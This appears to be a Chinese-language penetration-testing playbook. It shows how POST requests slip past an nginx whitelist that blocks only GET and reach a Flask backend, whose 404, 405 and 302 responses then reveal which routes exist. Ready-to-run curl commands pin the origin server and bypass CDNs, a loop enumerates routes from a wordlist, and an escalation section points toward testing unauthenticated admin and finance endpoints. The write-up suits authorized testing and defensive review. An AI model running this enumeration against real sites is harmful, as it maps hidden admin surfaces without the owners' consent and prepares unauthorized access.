# nginx exact-match 白名单「只挡 GET」→ POST 直落 Flask 的路由存在性 oracle

> 适用：前置 nginx 用一组 `location = /path { proxy_pass ... }` 精确白名单做访问控制、后端是 Flask/Werkzeug（或任何有原生 404/405 页的框架）的自研后台。
> 主张边界：只泄露「某条路由是否存在」一位信息，不产出业务数据、不产出会话，定 medium。
> **本条同时纠正一个常见误判**：「非白名单路径一律返回 nginx 502」只在 GET 上成立；换方法后可以正常打到应用层。

## 一、前置条件

- 目标域名的 :443/:80 由 nginx 按 Host 分流，且有 exact-match 白名单（非白名单路径 GET 回 nginx 原生 502/403）。
- 后端为 Flask/Werkzeug 这类会返回框架原生 404/405 页的应用。
- 必须**直连源站**，并固定 SNI/Host：
  - `curl --noproxy '*'`（走本机/平台代理会得到 502/000/被改写响应，是最常见的假阴性）
  - `--resolve <域名>:443:<源站IP>`（域名解析到 CDN 时尤其必须；不走 CDN 的源站直连同理）
  - 串行 ≥1s，避免被边缘限速/缓存污染
- 零账号、零 Cookie、零 Token。

## 二、四步复现

```bash
H='<目标域名>'; IP='<源站IP>'
C="curl -sS -k --noproxy '*' --resolve $H:443:$IP"
```

### 0) 可达性 + 指纹基线（必须先做，否则后面无法归因）

```bash
$C -D - -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H/api/health"
# 期望 200 / 小 JSON（白名单内端点，证明源站与 vhost 正确）
$C -D - -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H/admin/login"
# 期望 200 + 纯 HTML 登录表单（后台确实挂在这台源站上）
```

### 1) 阴性对照：同一条随机路径，GET 与 POST 各一发

```bash
R="zz_$(date +%s)_$RANDOM"

$C -D g.hdr -o g.body -w 'GET  %{http_code} %{size_download}\n' "https://$H/$R"
$C -X POST -H 'Content-Type: application/json' -d '{}' \
   -D p.hdr -o p.body -w 'POST %{http_code} %{size_download}\n' "https://$H/$R"

head -6 g.hdr; head -8 p.hdr
grep -o 'nginx' g.body                      # GET 体：<hr><center>nginx</center>
grep -o 'requested URL was not found' p.body  # POST 体：Flask 原生 404 文案
```

命中判据（两条同时成立才算数）：
- GET → **502**，`server: nginx`，`content-type: text/html`（无 charset），正文是 nginx 原生 502 页；
- 同路径 POST → **404**，`content-type: text/html; charset=utf-8`，正文是 Flask/Werkzeug 原生 `404 Not Found` 页（`<!doctype html><html lang=en><title>404 Not Found</title>…`），且常带 `access-control-allow-origin: *`。

### 2) 阳性对照 A：已知「只允许 GET」的注册路径，用 POST 打

```bash
$C -X POST -H 'Content-Type: application/json' -d '{}' -D - "https://$H/api/announcements" | head -8
# 期望 405 + `allow: GET, OPTIONS, HEAD`（Flask 的路由级方法语义，证明 POST 确实到达路由层）
```

### 3) 阳性对照 B：存在但需登录的路由，用 POST 打

```bash
$C -X POST --data '' -D - "https://$H/admin/announcements" | head -8
# 期望 302 + `location: /admin/login`（会话守卫在路由层生效）
```

### 4) 批量矩阵（可直接改成词表循环）

```bash
for u in /api/users /api/token-stats /api/announcements /admin/users /console /zzz_nosuch; do
  G=$($C -o /tmp/g.out -w '%{http_code}/%{size_download}' "https://$H$u")
  P=$($C -X POST -H 'Content-Type: application/json' -d '{}' \
        -o /tmp/p.out -w '%{http_code}/%{size_download}' "https://$H$u")
  echo "$u  GET=$G  POST=$P"
  sleep 1
done
```

## 三、判据表（POST/PATCH 下的四态）

| POST 观测 | 结论 |
|---|---|
| `404` + Flask 原生 404 页（`charset=utf-8`，207B 量级，文案 `requested URL was not found`） | 路由**不存在** |
| `405` + `allow: GET, OPTIONS, HEAD`（153B 量级） | 路由**存在**，但该方法不允许 → 拿到真实路径与允许方法 |
| `302` + `location: /admin/login` 或 `/agent/login`（211B 量级） | 路由**存在**，且有会话守卫 → 后台/管理面候选 |
| `200` + JSON/业务体 | 路由**存在且无鉴权** → 重点转入业务语义验证 |

同时注意：GET 侧只有白名单内路径可见（200/400 等业务响应），白名单外的 GET 一律是 nginx 502/403 —— **不能**据此判断路由不存在。

## 四、稳定性校准（必做，防偶发/缓存）

- 同一随机路径 **GET/POST 交错 ≥3 轮**：GET 恒 502、POST 恒 404，且两侧 body md5 各自恒定。
- 若两侧响应体 md5 会漂移（例如边缘缓存了某次 404），加随机路径后缀或换源站 IP 复核；不要用固定路径做基线。
- 长度只作参考：nginx 错误页体长随版本/配置变化（同一目标历史记录 552B，本次实测 150B），**判读以 `server:` 头 + 正文签名 + 方法差分 + md5 恒定性为准**，不要死记 content-length。

## 五、常见失败原因

1. **走了代理**：本机/平台 HTTP 代理会把 nginx 502 变成代理错误页（或 TLS EOF），整组结论作废。必须 `--noproxy '*'` + `--resolve` 钉源站。
2. **不带 Host/SNI 直连 IP**：落到默认 vhost（可能是别的站或 SPA 404），全盘假阴性。
3. **只测 GET 就下结论**：看到「所有非白名单路径 502」就断言「无暴露面」——这正是被本条推翻的旧结论；必须换 POST/PATCH 再打一次。
4. **把 nginx 502 当成 Flask 502**：看 `server:` 头、`content-type` 是否带 `charset=utf-8`、正文是否有 `requested URL was not found`。两者语义完全相反（前者=被前置层拦截，后者=应用内部错误）。
5. **把白名单内 GET 的业务错误当成 Oracle 例外**：某些白名单路径 GET 会返回 400/64B 等业务错误（例如 `/api/token-stats`），那是正常业务响应，不是绕过。
6. **只发一次就相信**：边缘可能缓存 404/502，必须交错多轮 + md5 恒定。
7. **换方法后仍全部 502**：说明该层白名单覆盖了所有方法（或 POST 走了另一个 upstream）→ 本条不成立，见证伪条件。
8. **某些路径 POST 返回全局 401/403**：说明存在全局鉴权兜底，四态判据需要重做基线（把该兜底响应从「存在」中剔除）。

## 六、影响与升级路径

- 直接收益：把前置 nginx 的白名单从「全局唯一判据」降级为「只覆盖 GET」，把可见暴露面从白名单里的几条扩展到**完整路由表**（含后台管理、资金/额度/运维等未公开端点）。
- 拿到路由表后，按四态里的 `200 + JSON` 与 `302` 两类继续做**未授权访问验证**（只读优先），不要在此步直接打写接口。
- 仍属信息面：仅泄露路由存在性一位信息，不产出数据/会话，定 medium；若后续在 `200 + JSON` 类路由上取得业务数据或管理权限，再按实际影响升级。

## 七、证伪条件

- 任一非白名单路径 POST 返回 nginx 原生 502/403（而不是 Flask 404/207）→ 方法维度绕过不成立，本条作废。
- 已注册且仅允许 GET 的路径，POST 不再返回 405+Allow，或同路径 GET/POST 响应源不再可分 → 判读方法失效。
- POST 与 GET 对同一随机路径返回同一份响应（同状态码同 md5）→ 说明没有方法维度差异。

## 八、最小复现记录（供对照）

```
随机路径 GET   → 502 / server: nginx / text/html（无 charset）/ nginx 原生 502 页
同路径  POST   → 404 / text/html; charset=utf-8 / 207B / Flask 原生 404 页
POST /api/announcements → 405 / 153B / allow: GET, OPTIONS, HEAD
POST /admin/announcements → 302 / 211B / location: /admin/login
GET  /api/announcements → 200 / 9030B（白名单内，业务 JSON）
```